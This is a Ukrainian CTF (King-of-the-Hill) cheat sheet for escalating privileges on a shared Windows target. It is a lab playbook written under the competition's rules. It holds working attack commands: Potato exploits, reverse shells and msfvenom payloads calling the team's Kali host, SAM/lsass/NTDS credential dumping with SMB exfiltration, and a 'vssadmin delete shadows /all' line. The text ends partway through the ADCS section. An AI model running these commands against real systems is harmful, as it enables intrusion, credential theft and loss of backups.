# Windows: privesc + KotH — робоча шпаргалка

> Для випадку, коли ціль BEST CTF '26 — **Windows** (WinRM / RDP / SMB foothold), етап 1 година, 3 команди на одній машині.
> Дзеркало розділу 11–15 підручника, але під Windows і з поправкою на те, що машина **спільна** і **скоринг живе на ній же**.
>
> **Позначки:** `TEAM` = назва нашої команди (підставляй свою) · `10.0.<G>0.10` = наша ціль · `10.8.<G>.x` = наша Kali ·
> **На цілі** = виконується на 10.0.<G>0.10 · **Kali** = у нас · `⚠ бан` = дія, за яку знімають бали, і чим її замінити.
>
> **Правила, які визначають усе нижче:** не вимикати машину · не видаляти сервіси й системні файли · не чіпати прапорці ·
> не блокувати фаєрволом · без DoS/флуду/брутфорсу · без AI на цілі під час етапу.

**Зміст:**
[0 тріаж](#0-60-секундний-тріаж) ·
[1 токени](#1-токен-привілеї-seimpersonate--system) ·
[2 сервіси/DLL](#2-слабкі-права-на-сервіси-та-dll) ·
[3 AlwaysInstallElevated](#3-alwaysinstallelevated) ·
[4 автозапуск](#4-автозапуск-реєстр-і-задачі) ·
[5 SeBackup](#5-sebackupprivilege--serestoreprivilege--хеші) ·
[6 паролі](#6-полювання-на-паролі--найдешевший-privesc) ·
[7 ADCS](#7-adcs-esc1esc8) ·
[8 Kerberoast/AS-REP](#8-kerberoast--as-rep) ·
[9 ACL](#9-acl-абьюз-в-ad) ·
[10 LAPS](#10-laps) ·
[11 MSSQL](#11-mssql) ·
[12 WinRM](#12-winrm--pssession) ·
[13 PATH/ProgramData](#13-записувані-теки-в-path-і-cprogramdata) ·
[14 LOLBAS](#14-lolbas-доставка-і-запуск) ·
[king.txt](#windows-kingtxt--знайти-записати-втримати) ·
[моніторинг](#моніторинг-і-вибивання) ·
[A прапорці](#додаток-a-прапорці-на-windows) ·
[B офлайн-набір](#додаток-b-офлайн-набір-доставка-з-kali) ·
[таблиця](#підсумкова-таблиця-векторів)

---

> **Адресація (правило 3.2).** Наша підмережа `10.8.<G>.x` → наша ціль `10.0.<G>0.10`
> (напр. `10.8.1.x → 10.0.10.10`, `10.8.8.x → 10.0.80.10`). Нижче `<G>` — номер нашої
> групи; підстав його один раз. Чужі `10.0.<інші>0.10` і `10.8.<інші>.x` — не чіпати.

## 0. 60-секундний тріаж

Мета — за одну хвилину відповісти на три питання: **хто я**, **що вже відкрито**, **чи вже хтось сидить**. Усе нижче — один прогін, копіювати блоком.

### 0.1 Один блок

**На цілі, cmd:**
```cmd
whoami /all
hostname & systeminfo | findstr /i "OS Name OS Version System Boot Time Hotfix"
net localgroup administrators
net localgroup "Remote Desktop Users" & net localgroup "Remote Management Users"
cmdkey /list
tasklist /svc | findstr /i "svchost spooler mssql sqlservr w3wp httpd tomcat"
net share & net use
netstat -ano | findstr LISTENING | findstr /v "127.0.0.1"
schtasks /query /fo LIST /v | findstr /i "TaskName Run As User Task To Run"
attrib C:\king.txt 2>nul & icacls C:\king.txt 2>nul
```

**На цілі, PowerShell (те саме глибше):**
```powershell
$ExecutionContext.SessionState.LanguageMode
whoami /priv
Get-HotFix | Sort-Object InstalledOn -Desc | Select-Object -First 12
Get-Service | Where-Object {$_.Status -eq 'Running'} | Select Name,DisplayName,StartType
Get-CimInstance Win32_Service | Select Name,StartName,PathName,StartMode | Sort StartName
Get-ScheduledTask | Where-Object {$_.TaskPath -notlike '\Microsoft\*'} | Select TaskName,TaskPath,State
Get-Content (Get-PSReadLineOption).HistorySavePath -ErrorAction SilentlyContinue | Select -Last 200
Get-CimInstance -Namespace root/SecurityCenter2 -ClassName AntiVirusProduct | Select displayName,productState
Get-Process | Where-Object {$_.Name -match 'MsMpEng|CSFalcon|SentinelAgent|cb|Cyvera|winlogbeat|osquery'} | Select Name,Id
fltmc 2>$null
Get-NetTCPConnection -State Listen | Where-Object {$_.LocalAddress -notmatch '^(127\.|::1)'} | Select LocalPort,OwningProcess
quser 2>$null
```

### 0.2 Що кожен вивід каже

| Команда | Що вирішує |
|---|---|
| `whoami /all` | **Найважливіший рядок етапу.** Групи → `Backup Operators` / `Server Operators` / `Print Operators` / `Hyper-V Admins` / `Remote Management Users`. Привілеї → `SeImpersonatePrivilege`, `SeAssignPrimaryTokenPrivilege`, `SeBackupPrivilege`, `SeRestorePrivilege`, `SeDebugPrivilege`, `SeTakeOwnershipPrivilege`, `SeLoadDriverPrivilege`, `SeTcbPrivilege`, `SeCreateTokenPrivilege`, `SeManageVolumePrivilege`. Один `Enabled`/`Disabled` тут економить 30 хвилин |
| `systeminfo` + `Get-HotFix` | Build і сервіси визначають Potato: JuicyPotato (Server 2008 R2–2016, Win 10 ≤1803, потрібен CLSID), PrintSpoofer (Server 2016–2022, Win 10/11, потрібен живий Spooler), GodPotato (Server 2012–2022, Win 8–11, без Spooler), RoguePotato (Server 2019+, редиректор на порту 135). Список KB → чи закриті PrintNightmare (KB5004945), HiveNightmare (KB5005357, SeriousSAM) |
| `net localgroup administrators` | Чи я вже адмін (тоді privesc не потрібен — потрібен SYSTEM/UAC-обхід) і **скільки ще людей у групі** — це інші команди |
| `net localgroup "Remote Management Users"` | Чи пускає WinRM під нашим юзером. Нема — WinRM не наш вхід, шукай SMB exec |
| `cmdkey /list` | Збережені облікові дані → `runas /savecred` = миттєва ескалація без експлойта |
| `tasklist /svc` | Хто крутиться під `NT AUTHORITY\SYSTEM` і які сервіси є. `spooler` живий → PrintSpoofer доступний |
| `net share` | Чи є шари з правами запису — і чи не лежить там наш `king.txt`/бекапи |
| `netstat -ano` | Що слухає назовні (1433 MSSQL, 5985 WinRM, 80 IIS) → наступний вектор. Порт, якого не було в nmap = локальний сервіс, часто з прапорцем |
| `schtasks /query /v` | Задачі поза `\Microsoft\` → ціль для writable-скрипта, і часто там лежать паролі в `Run As User` |
| `attrib`/`icacls C:\king.txt` | **Файл скорингу вже існує?** Хто ним володіє, чи є `(F)` у `Users`, чи стоїть `R` |
| `SessionState.LanguageMode` | `ConstrainedLanguage` → половина PowerShell-тулз не заведеться, одразу переходь на cmd/LOLBAS (Додаток B) |
| `AntiVirusProduct` / `fltmc` | Defender/EDR живий → не лий сирі PE у `C:\Windows\Temp`; краще .NET-тулза в пам'ять або LOLBAS |
| `quser` | **Хто вже на машині.** Порожньо = ми перші; чужі сесії = треба знати, кого вибивати (розділ «Моніторинг») |

### 0.3 Куди бігти за результатом

```
SeImpersonatePrivilege / SeAssignPrimaryTokenPrivilege = Enabled ──► §1  GodPotato/PrintSpoofer        (2–5 хв)
cmdkey /list непорожній ────────────────────────────► §6  runas /savecred                (1 хв)
Backup Operators / SeBackupPrivilege ───────────────► §5  reg save → secretsdump          (5 хв)
Сервіс у нестандартній теці / unquoted path ────────► §2  accesschk → підміна бінаря      (5–15 хв)
Обидва AlwaysInstallElevated = 0x1 ─────────────────► §3  msiexec                          (2 хв)
1433 відкритий ─────────────────────────────────────► §11 xp_cmdshell / impersonate       (2–5 хв)
Домен є, є юзерські креды ──────────────────────────► §7–§10 ADCS / Kerberoast / ACL / LAPS (5–20 хв)
Нічого з карти привілеїв ───────────────────────────► §6 полювання на паролі → реюз        (10 хв)
```
> Правило етапу: **§1 і §6 завжди першими**. Вони найшвидші й не ламають машину. AD-вектори — тільки якщо §1/§6 пусті.

---

## 1. Токен-привілеї: `SeImpersonatePrivilege` / `SeAssignPrimaryTokenPrivilege` → SYSTEM

**Найчастіший і найшвидший шлях.** Присутній майже завжди, якщо foothold — це IIS app pool, MSSQL service account, будь-який service account, або шел через `xp_cmdshell`.

### 1.1 Перевірка
**На цілі, cmd:**
```cmd
whoami /priv | findstr /i "SeImpersonatePrivilege SeAssignPrimaryTokenPrivilege SeDebugPrivilege SeBackupPrivilege SeRestorePrivilege SeTakeOwnershipPrivilege SeLoadDriverPrivilege SeTcbPrivilege SeCreateTokenPrivilege SeManageVolumePrivilege"
whoami /groups | findstr /i "S-1-5-32-544 BUILTIN"
sc query Spooler | findstr STATE
```

### 1.2 Вибір Potato за build
| ОС / Умови | Інструмент | Механізм і вимоги |
|---|---|---|
| Win 7–10 (≤1803) / Server 2008 R2–2016 | `JuicyPotato.exe` | DCOM OXID (блокується з 1809/2019); **обов'язковий CLSID під ОС** (`-c "{CLSID}"`) |
| Win 10/11 / Server 2016–2022 (Spooler On) | `PrintSpoofer64.exe` | Spooler named pipe impersonation; **потрібен живий Spooler** (`spoolsv.exe`) |
| Win 8–11 / Server 2012–2022 (будь-який) | `GodPotato.exe` | DCOM/RPC storage CoGetInstance; **не залежить від Spooler**, найуніверсальніший |
| Server 2019+ (без Spooler, через проксі) | `RoguePotato.exe` | Обходить захист 2019+ редиректом OXID через наш Kali `socat` (порт 135) |

### 1.3 Запуск
**На цілі, cmd (підняти тулзу спершу — Додаток B):**
```cmd
C:\Windows\Temp\GodPotato.exe -cmd "cmd /c whoami"
C:\Windows\Temp\GodPotato.exe -cmd "cmd /c net localgroup administrators TEAM /add"

C:\Windows\Temp\PrintSpoofer64.exe -i -c cmd
C:\Windows\Temp\PrintSpoofer64.exe -c "C:\Windows\Temp\nc.exe 10.8.<G>.x 4444 -e cmd"

:: JuicyPotato обов'язково вимагає валідний CLSID під поточну ОС (-c):
C:\Windows\Temp\JuicyPotato.exe -l 53375 -p c:\windows\system32\cmd.exe -a "/c C:\Windows\Temp\nc.exe 10.8.<G>.x 4444 -e cmd" -t * -c "{e60687f1-01a1-40aa-86ac-db1c5c1662e3}"
```
**Kali** — слухач:
```bash
rlwrap nc -lvnp 4444
```

`RoguePotato` вимагає редиректора на порту 135 у нас (**Kali**, потрібен root — порт <1024):
```bash
sudo socat tcp-listen:135,reuseaddr,fork tcp:10.0.<G>0.10:9999
```
**На цілі:** `RoguePotato.exe -r 10.8.<G>.x -e "C:\Windows\Temp\nc.exe 10.8.<G>.x 4444 -e cmd" -l 9999`

Перевірка, що ескалація вдалась (**На цілі, cmd**):
```cmd
whoami
:: очікування: nt authority\system
net localgroup administrators
```

### 1.4 Інші привілеї — короткий довідник
| Привілей | Що робить | Команда / Вектор |
|---|---|---|
| `SeImpersonatePrivilege` | імперсонація токена клієнта (Potato-атаки) | §1 (GodPotato, PrintSpoofer) → прямий SYSTEM |
| `SeAssignPrimaryTokenPrivilege` | призначення первинного токена новому процесу | `CreateProcessAsUser` / JuicyPotato `-t u` / GodPotato |
| `SeDebugPrivilege` | читає пам'ять `lsass.exe` або інжектує код у SYSTEM-процеси | `procdump.exe -accepteula -ma lsass.exe C:\Windows\Temp\l.dmp` → mimikatz `sekurlsa::minidump` |
| `SeBackupPrivilege` | читає будь-який файл чи ключ реєстру в обхід ACL (режим бекапу) | §5 (`robocopy /B`, `reg save HKLM\SAM`) |
| `SeRestorePrivilege` | перезапис будь-якого файла чи ключа реєстру в обхід ACL | підміна бінарів сервісів, системних DLL або ImagePath |
| `SeTakeOwnershipPrivilege` | примусова зміна власника будь-якого об'єкта | `takeown /f C:\path\file` → `icacls C:\path\file /grant "%USERNAME%":F` |
| `SeTcbPrivilege` | «Act as part of operating system» (довірений контекст TCB) | створення токенів довільних юзерів через `LsaLogonUser` |
| `SeCreateTokenPrivilege` | пряме створення токенів з будь-якими SID та правами | `NtCreateToken` (tokensvcs) → генерація повноправного SYSTEM-токена |
| `SeLoadDriverPrivilege` | завантаження драйвера в ядро (BYOVD, Capcom.sys) | EoPLoadDriver + Capcom.sys → Ring 0 RCE |
| `SeManageVolumePrivilege` | низькорівневий запис на диск/MFT в обхід файлової системи | SeManageVolumeExploit.exe |
| Членство в `Administrators` (Medium IL) | UAC-обхід (якщо `EnableLUA=1`, фільтрований токен) | `fodhelper.exe` / `UACME` для переходу у High IL без запиту |
> **Обережно з `SeDebugPrivilege` на KotH:** дамп `lsass` іноді валить сесії інших команд і точно лякає EDR. Не критично для правил, але роби один раз і не в циклі.

---

## 2. Слабкі права на сервіси та DLL

Другий за швидкістю після токенів. Працює, коли ми вже в `Administrators` (або коли сервіс крутиться під нашим юзером).

### 2.1 Enum — три речі одночасно
**На цілі, cmd:**
```cmd
accesschk64.exe -accepteula -uwcqv "Authenticated Users" * 2>nul | findstr /i "SERVICE_ALL_ACCESS SERVICE_CHANGE_CONFIG SERVICE_START WRITE_DAC WRITE_OWNER"
accesschk64.exe -accepteula -uwcqv "Users" * 2>nul | findstr /i "SERVICE_ALL_ACCESS SERVICE_CHANGE_CONFIG"
accesschk64.exe -accepteula -uwdqs "Users" "C:\Program Files" "C:\Program Files (x86)" "C:\ProgramData"
:: права на сам ключ реєстру сервісу (дає змогу переписати ImagePath без прав на файл)
accesschk64.exe -accepteula -uvwqk "HKLM\System\CurrentControlSet\Services" 2>nul | findstr /i "KEY_ALL_ACCESS KEY_WRITE"
```
**На цілі, PowerShell (unquoted path + writable binary одним махом):**
```powershell
Get-CimInstance Win32_Service | Where-Object {
  $_.PathName -notmatch '^"' -and $_.PathName -match ' ' -and $_.StartMode -eq 'Auto'
} | Select-Object Name,PathName,StartName

Get-CimInstance Win32_Service | ForEach-Object {
  if ($_.PathName) {
    $exe = ($_.PathName -replace '^"([^"]+)".*','$1') -replace '^(\S+\.exe).*','$1'
    if (Test-Path $exe) {
      $acl = Get-Acl $exe
      $bad = $acl.Access | Where-Object {
        $_.IdentityReference -match 'BUILTIN\\(Users|Everyone)|Authenticated Users' -and
        $_.FileSystemRights -match 'Write|Modify|FullControl'
      }
      if ($bad) { [pscustomobject]@{Svc=$_.Name; Exe=$exe; Who=($bad.IdentityReference -join ',')} }
    }
  }
}
```
**На цілі, icacls по конкретному бінарю:**
```cmd
icacls "C:\Program Files\Vuln\svc.exe"
```

### 2.2 Атака A — підміна бінаря (writable exe)
**Важливо:** поки сервіс **запущений**, його `.exe` відкритий без `FILE_SHARE_WRITE` — `copy /Y` поверх нього впаде з *«The process cannot access the file because it is being used by another process»*. Тому порядок такий: спершу зупинити сервіс, потім підмінити, потім запустити. Якщо `sc stop` відмовляє (`Access is denied`) — у нас нема `SERVICE_STOP`, і цей шлях закритий; переходь до зміни `ImagePath` (нижче).

**На цілі, cmd:**
```cmd
copy "C:\Program Files\Vuln\svc.exe" C:\Windows\Temp\svc.exe.orig
sc stop VulnSvc
copy /Y C:\Windows\Temp\payload.exe "C:\Program Files\Vuln\svc.exe"
sc start VulnSvc
```
> Якщо навіть після `sc stop` файл зайнятий — сервіс має залежні процеси: `sc queryex VulnSvc` → `taskkill /PID <pid> /F` (точковий PID, не `/IM`).
**Або** (чистіше, без заміни файла) — зміна `ImagePath`:
```cmd
sc qc VulnSvc
sc config VulnSvc binPath= "cmd /c C:\Windows\Temp\payload.exe"
sc stop VulnSvc & sc start VulnSvc
sc config VulnSvc binPath= "C:\Program Files\Vuln\svc.exe"
```
> ⚠ бан (правило «не видаляти сервіси / не вимикати машину»): `sc delete`, `sc stop` на службі, від якої залежить скоринг, `Remove-Service`. **Що робити замість:** змінюй `binPath` **тільки** на сервісі, який не є частиною скорингу, і після отримання SYSTEM поверни оригінальний `binPath` (рядок вище). Сервіс має лишитися в стані `RUNNING`.

### 2.3 Атака B — unquoted service path
Windows шукає в такому порядку для `C:\Program Files\Vuln\My Service\svc.exe`:
```
C:\Program.exe
C:\Program Files\Vuln\My.exe
C:\Program Files\Vuln\My Service\svc.exe
```
Пишемо в найкоротший **записуваний** префікс:
```cmd
:: спершу перевір права (шукай (F) або (M) для Users/Authenticated Users)
icacls "C:\Program Files\Vuln"
copy C:\Windows\Temp\payload.exe "C:\Program Files\Vuln\My.exe"
sc stop Svc
sc start Svc
```
> Зазвичай `C:\` і `C:\Program Files` недоступні на запис — тоді unquoted path дає нуль. Перевіряй `icacls`, не витрачай час.

### 2.4 Атака C — DLL hijack
Сервіс вантажить DLL з теки, куди ми пишемо (часто `C:\ProgramData\*` або тека самого сервісу). Знайти зручніше за все Process Monitor-ом, але на етапі швидше так:
```powershell
Get-CimInstance Win32_Service | ForEach-Object {
  $d = Split-Path (($_.PathName -replace '^"([^"]+)".*','$1')) -Parent
  if ($d -and (Test-Path $d)) {
    $a = Get-Acl $d
    if ($a.Access | Where-Object { $_.IdentityReference -match 'Users|Everyone|Authenticated Users' -and $_.FileSystemRights -match 'Write|Modify|FullControl' }) { $d }
  }
}
```
Генерація DLL (**Kali**):
```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.8.<G>.x LPORT=4444 -f dll -o hijack.dll
```

---

## 3. AlwaysInstallElevated

Перевірка — 5 секунд, експлуатація — 2 хвилини. Але на свіжих збірках майже завжди вимкнено, тому це **швидка перевірка, а не план А**.

```cmd
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```
Обидва мусять бути `0x1`. Далі:
```bash
# Kali
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.8.<G>.x LPORT=4444 -f msi -o evil.msi
```
```cmd
:: На цілі
msiexec /quiet /qn /i C:\Windows\Temp\evil.msi
```
> Побічний ефект: MSI ставиться як SYSTEM і лишає записи в `HKLM\...\Installer`. Це не заборонено, але це **видимо** — інші команди побачать новий продукт у `Get-WmiObject Win32_Product`.

---

## 4. Автозапуск: реєстр і задачі

Працює, коли ми можемо писати у файл/ключ, який виконується під вищим контекстом. На спільній машині це повільно (треба дочекатися логону/перезапуску задачі), тому **нижче §1–§3**.

### 4.1 Реєстр
**На цілі, cmd:**
```cmd
reg query "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" /s
reg query "HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" /s
reg query "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce" /s
reg query "HKLM\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Run" /s
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v Userinit
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v Shell
```
**На цілі, PowerShell — знайти запис, чий бінарь нам доступний на запис:**
```powershell
$keys = @(
 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run',
 'HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run',
 'HKLM:\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Run'
)
foreach ($k in $keys) {
  if (Test-Path $k) {
    (Get-ItemProperty $k).PSObject.Properties |
      Where-Object {$_.Name -notmatch '^PS'} |
      ForEach-Object {
        $exe = ($_.Value -replace '^"([^"]+)".*','$1') -replace '^(\S+\.exe).*','$1'
        if (Test-Path $exe) {
          $a = Get-Acl $exe
          if ($a.Access | Where-Object { $_.IdentityReference -match 'Users|Everyone|Authenticated' -and $_.FileSystemRights -match 'Write|Modify|FullControl' }) {
            "$($_.Name) -> $exe"
          }
        }
      }
  }
}
```
Підміна — як у §2.2 (`copy /Y`), ефект — при наступному логоні користувача.

> ⚠ бан (ризик зламати вхід): не чіпай `Winlogon\Userinit` і `Winlogon\Shell` на спільній машині — зламаний `Userinit` = ніхто не залогається, включно з тобою, і скоринг падає. **Альтернатива:** `Run`-ключ конкретного юзера або Scheduled Task (§4.2). Обидва відновлювані одним `reg delete`.

### 4.2 Задачі
```cmd
schtasks /query /fo LIST /v | findstr /i "TaskName Run As User Task To Run Schedule"
accesschk64.exe -accepteula -uwdqs "Users" C:\Windows\System32\Tasks C:\ProgramData\Tasks C:\Scripts
```
**На цілі, PowerShell — задачі, чиї скрипти нам доступні:**
```powershell
Get-ScheduledTask | Where-Object {$_.TaskPath -notlike '\Microsoft\*'} | ForEach-Object {
  $t = $_
  $t.Actions | ForEach-Object {
    $p = $_.Execute + ' ' + $_.Arguments
    if ($p -match '\.(ps1|bat|vbs|cmd|exe)') {
      $f = [regex]::Match($p, '[A-Za-z]:\\[^"'' ]+\.(ps1|bat|vbs|cmd|exe)').Value
      if ($f -and (Test-Path $f)) {
        $a = Get-Acl $f
        $w = $a.Access | Where-Object { $_.IdentityReference -match 'Users|Everyone|Authenticated' -and $_.FileSystemRights -match 'Write|Modify|FullControl' }
        if ($w) { "$($t.TaskName) | $f | $($t.Principal.UserId) | $($t.Principal.RunLevel)" }
      }
    }
  }
}
```
Дописати в скрипт (не перезаписувати!):
```powershell
Add-Content -Path 'C:\Scripts\backup.ps1' -Value "`nStart-Process C:\Windows\Temp\payload.exe"
```
Прискорити — запустити задачу руками, якщо є право:
```cmd
schtasks /run /tn "\Custom\BackupJob"
```

---

## 5. `SeBackupPrivilege` / `SeRestorePrivilege` → хеші

Доступно членам `Backup Operators` (і іноді `Server Operators`). Дає локальні хеші → pass-the-hash → SYSTEM без жодного експлойта.

### 5.1 Хеші локальних акаунтів
**На цілі, cmd:**
```cmd
whoami /priv | findstr /i "SeBackupPrivilege SeRestorePrivilege"
reg save HKLM\SAM     C:\Windows\Temp\SAM.hiv /y
reg save HKLM\SYSTEM  C:\Windows\Temp\SYSTEM.hiv /y
reg save HKLM\SECURITY C:\Windows\Temp\SECURITY.hiv /y
```
Винести (**На цілі**):
```cmd
copy C:\Windows\Temp\*.hiv \\10.8.<G>.x\share\
```
або **Kali**:
```bash
impacket-smbserver share ~/loot -smb2support -username koth -password 'koth123'
```
Розбір (**Kali**):
```bash
impacket-secretsdump -sam SAM.hiv -system SYSTEM.hiv -security SECURITY.hiv LOCAL
# далі:
impacket-psexec -hashes :<NTLM_admin> Administrator@10.0.<G>0.10
nxc smb 10.0.<G>0.10 -u Administrator -H <NTLM_admin> -x "whoami"
```

### 5.2 Копіювання файла в обхід ACL
```powershell
# без сторонніх тулз — robocopy у режимі бекапу
robocopy /B C:\Users\Administrator\Desktop C:\Windows\Temp king.txt
```
```powershell
# якщо є модуль SeBackupPrivilege (FileSystemAccess)
Copy-FileSeBackupPrivilege 'C:\Users\Administrator\Desktop\king.txt' .\king.txt
```

### 5.3 `NTDS.dit` (лише якщо ціль — DC)
Створи скрипт `C:\Windows\Temp\ds.txt` (саме файл, не інтерактив — інакше `diskshadow` чекає вводу):
```
set context persistent nowriters
set metadata C:\Windows\Temp\ds.cab
begin backup
add volume C: alias c
create
expose %c% Z:
end backup
```
Запуск і копіювання (**На цілі, cmd**):
```cmd
diskshadow /s C:\Windows\Temp\ds.txt
robocopy /B Z:\Windows\NTDS C:\Windows\Temp ntds.dit
reg save HKLM\SYSTEM C:\Windows\Temp\SYSTEM.hiv /y
```
**Kali:** `impacket-secretsdump -ntds ntds.dit -system SYSTEM.hiv LOCAL`

**Прибирання (обов'язково).** Тіньова копія, що висить, — це зміна стану системи, яку орги помітять, і вона тримає диск. Прибирай **тим самим** механізмом, у новому скрипті `C:\Windows\Temp\ds_clean.txt`:
```
unexpose Z:
delete shadows all
```
```cmd
diskshadow /s C:\Windows\Temp\ds_clean.txt
del C:\Windows\Temp\ds.txt C:\Windows\Temp\ds_clean.txt C:\Windows\Temp\ds.cab
vssadmin list shadows
:: Швидке повне очищення тіньових копій (cmd):
vssadmin delete shadows /all /quiet 2>nul
Останній рядок має показати, що наших тіньових копій більше нема. Якщо `delete shadows all` прибрав і чужі копії — це не порушення (ми не чіпали прапорців), але перевір, що сервіси живі.

---

## 6. Полювання на паролі — найдешевший privesc

Половина Windows-машин на KotH падає не від експлойта, а від пароля в `unattend.xml`. **Роби це паралельно з §1.**

### 6.1 `cmdkey` → `runas`
```cmd
cmdkey /list
```
Побачив `Domain: INTERACTIVE, Target: Domain:target=...` →
```cmd
runas /savecred /user:DOMAIN\administrator "cmd /c whoami > C:\Windows\Temp\out.txt"
type C:\Windows\Temp\out.txt
```
`/savecred` не питає пароля — Credential Manager віддає його сам.

### 6.2 PSReadLine history
```powershell
Get-Content (Get-PSReadLineOption).HistorySavePath -ErrorAction SilentlyContinue
Get-ChildItem C:\Users\*\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt -ErrorAction SilentlyContinue |
  Select-String -Pattern 'pass|pwd|cred|net use|runas|sqlcmd|-p ' | Select -First 80
```
```cmd
findstr /s /i /c:"net use" /c:"runas" /c:"-Password" %APPDATA%\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

### 6.3 Файли-джерела
```powershell
# найшвидше — точковий пошук, не рекурсія по всьому C:
$paths = @(
 'C:\unattend.xml','C:\autounattend.xml',
 'C:\Windows\Panther\unattend.xml','C:\Windows\Panther\Unattend\Unattend.xml',
 'C:\Windows\System32\Sysprep\sysprep.xml','C:\Windows\System32\Sysprep\Autounattend.xml',
 'C:\inetpub\wwwroot\web.config',
 'C:\Windows\System32\inetsrv\config\applicationHost.config'
)
$paths | Where-Object {Test-Path $_} | ForEach-Object { "== $_"; Select-String -Path $_ -Pattern 'Password|UserName|connectionString' -ErrorAction SilentlyContinue }
```
```powershell
# .git-credentials, .rdp, .vnc, .ppk, .kdbx, ssh-ключі
Get-ChildItem C:\Users,C:\inetpub,C:\ProgramData -Recurse -Force -ErrorAction SilentlyContinue -Include .git-credentials,*.rdp,*.vnc,*.ppk,*.kdbx,id_rsa,*.ovpn |
  Select-Object FullName,Length
```
```cmd
:: вміст .rdp: password 51:b:<DPAPI-блоб>
findstr /s /i /c:"password 51:b:" C:\Users\*.rdp
```
Блоб прив'язаний до DPAPI **того** користувача, тому розшифровка йде або під ним, або з його masterkey.

**На цілі, під тим самим юзером (mimikatz):**
```
dpapi::blob /in:C:\Users\u\Desktop\srv.rdp /unprotect
```
⚠ mimikatz — це PE, який Defender ріже першим. Спершу `Bypass-4MSI` (B.5) або винеси `.rdp` + masterkey на Kali.

**Kali** (коли є masterkey із `%APPDATA%\Microsoft\Protect\<SID>\`):
```bash
impacket-dpapi masterkey -file <guid> -sid S-1-5-21-...-1001 -password 'Pass'
impacket-dpapi blob -file rdp.blob -key 0x<masterkey-hex>
```

### 6.4 GPP `cpassword` (SYSVOL)
```cmd
findstr /S /I /C:"cpassword" \\10.0.<G>0.10\SYSVOL\*\Policies\*.xml
dir /s /b \\10.0.<G>0.10\SYSVOL\*\Policies\ 2>nul | findstr /i "groups.xml services.xml scheduledtasks.xml drives.xml printers.xml"
```
**Kali:**
```bash
gpp-decrypt 'VPe/o9YRyz2cksnYRbNeQj35w9KxQ5ttbvtRaAVqxaE'
nxc smb 10.0.<G>0.10 -u user -p pass -M gpp_password
nxc smb 10.0.<G>0.10 -u user -p pass -M gpp_autologin
```

### 6.5 DPAPI
```powershell
$sid = (New-Object Security.Principal.NTAccount($env:USERNAME)).Translate([Security.Principal.SecurityIdentifier]).Value
Get-ChildItem "$env:APPDATA\Microsoft\Credentials"             -Force -Recurse -ErrorAction SilentlyContinue | Select FullName,Length
Get-ChildItem "$env:APPDATA\Microsoft\Protect\$sid"            -Force -Recurse -ErrorAction SilentlyContinue | Select FullName,Length
Get-ChildItem "$env:LOCALAPPDATA\Microsoft\Vault"              -Force -Recurse -ErrorAction SilentlyContinue | Select FullName,Length
Get-ChildItem C:\Users\*\AppData\Local\Microsoft\Credentials -Force -Recurse -ErrorAction SilentlyContinue | Select FullName,Length
```
**Kali:** `impacket-dpapi masterkey -file <guid> -sid <SID> -password <pass>` → `impacket-dpapi credential -file <cred> -key <hex>`
**На цілі (mimikatz):** `dpapi::cred /in:C:\Users\u\AppData\Local\Microsoft\Credentials\<id>` → `sekurlsa::dpapi`

### 6.6 Менеджери й клієнти
```powershell
Get-ChildItem 'C:\Users\*\AppData\Roaming\mRemoteNG\confCons.xml' -Force -ErrorAction SilentlyContinue
reg query "HKCU\Software\SimonTatham\PuTTY\Sessions" /s
```
```
# mRemoteNG: пароль у confCons.xml, ключ за замовчуванням — "mR3m"
# PuTTY: зберігає proxy-паролі; SSH-паролі НЕ зберігає
# WinSCP: HKCU\Software\Martin Prikryl\WinSCP 2\Sessions
```
```cmd
reg query "HKCU\Software\Martin Prikryl\WinSCP 2\Sessions" /s 2>nul
```
**Kali:** `python3 winscppasswd.py -f WinSCP.ini`

---

## 7. ADCS: ESC1–ESC8

Тільки якщо ціль у домені **і** є CA. На 1-годинному етапі це 15–20 хвилин — берись, лише коли §1/§6 пусті.

### 7.1 Розвідка (Kali)
```bash
certipy find -u user@DOM.LOCAL -p 'Pass' -dc-ip 10.0.<G>0.10 -vulnerable -stdout
```
| ESC | Суть (Trigger Condition) | Ознака у виводі `certipy` |
|---|---|---|
| **ESC1** | Client-auth EKU + `ENROLLEE_SUPPLIES_SUBJECT` (SAN) + low-priv enrollee + no manager approval | `[!] Vulnerabilities: ESC1` |
| **ESC2** | `Any Purpose` EKU (або без EKU / SubCA) + low-priv enrollee + no manager approval | `[!] Vulnerabilities: ESC2` |
| **ESC3** | `Certificate Request Agent` EKU (Enrollment Agent) без approval → запит сертифіката від імені іншого юзера | `[!] Vulnerabilities: ESC3` |
| **ESC4** | Writable template: low-priv юзер має `GenericAll`/`WriteDacl`/`WriteProperty` на шаблон в AD → зміна на ESC1 | `[!] Vulnerabilities: ESC4` |
| **ESC5** | Слабкі ACL на PKI/CA об'єкти в AD (CA container, AIA, CDP) → підміна параметрів CA | `[!] Vulnerabilities: ESC5` |
| **ESC6** | `EDITF_ATTRIBUTESUBJECTALTNAME2` на CA → будь-який шаблон приймає довільний SAN (UPN) | `[!] Vulnerabilities: ESC6` |
| **ESC7** | `ManageCA` (увімкнення прапорців/шаблонів) або `ManageCertificates` (апрув запитів) на CA | `[!] Vulnerabilities: ESC7` |
| **ESC8** | HTTP web enrollment (`/certsrv/`) без EPA і без обов'язкового SSL → NTLM relay від коерції хоста | `[!] Vulnerabilities: ESC8` |

### 7.2 ESC1
```bash
certipy req -u user@DOM.LOCAL -p 'Pass' -ca 'CORP-CA' -template 'VulnTemplate' \
            -upn administrator@DOM.LOCAL -dc-ip 10.0.<G>0.10
certipy auth -pfx administrator.pfx -dc-ip 10.0.<G>0.10
```
